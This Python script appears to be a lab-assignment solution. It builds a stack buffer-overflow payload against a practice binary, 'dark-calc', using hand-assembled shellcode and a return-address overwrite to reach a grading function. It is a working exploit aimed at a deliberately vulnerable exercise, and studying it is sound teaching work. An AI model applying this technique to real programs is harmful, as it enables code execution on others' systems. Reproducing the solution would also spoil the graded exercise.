#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (stack execution).

dark-calc is linked with --wrap=main: __wrap_main pivots rsp onto an
8 MiB RWX arena that the binary itself mmap()s at the fixed address
0x721000000000 (it exits if the address is not honoured), so every
frame address is deterministic:
    main rbp = 0x721000800ff0
    input rbp = 0x721000800fe0
    expression buffer = 0x721000800fd0 (rbp-0x10)

Payload layout (input()'s frame, gets has no length check):
    0x00..0x0d  shellcode: push 4; pop rdi; push grade_eval x2; ret
    0x0e..0x0f  'A' padding (rest of the 16-byte buffer)
    0x10..0x17  'A' padding (saved rbp slot)
    0x18..0x1f  return address -> 0x721000800fd0 (the shellcode)

The doubled push keeps rsp ≡ 8 (mod 16) when grade_eval is entered,
otherwise glibc's printf crashes on the misaligned stack. Input stays
under 48 content bytes so gets() never reaches the guard page at the
top of the arena. grade_eval(4) prints "Hope A will be your grade!".
"""
import sys

BUF = 0x721000800FD0  # expression buffer, fixed by the binary's own mmap
GRADE_EVAL = 0x401A87

# push 4; pop rdi; push GRADE_EVAL; push GRADE_EVAL; ret
shellcode = (
    b"\x6a\x04\x5f"
    + b"\x68" + GRADE_EVAL.to_bytes(4, "little")
    + b"\x68" + GRADE_EVAL.to_bytes(4, "little")
    + b"\xc3"
)
assert 0 < len(shellcode) <= 16  # must fit in the 16-byte expression buffer

payload = shellcode
payload += b"A" * (24 - len(shellcode))  # fill buffer + saved rbp
payload += BUF.to_bytes(8, "little")     # return address -> shellcode

sys.stdout.buffer.write(payload)
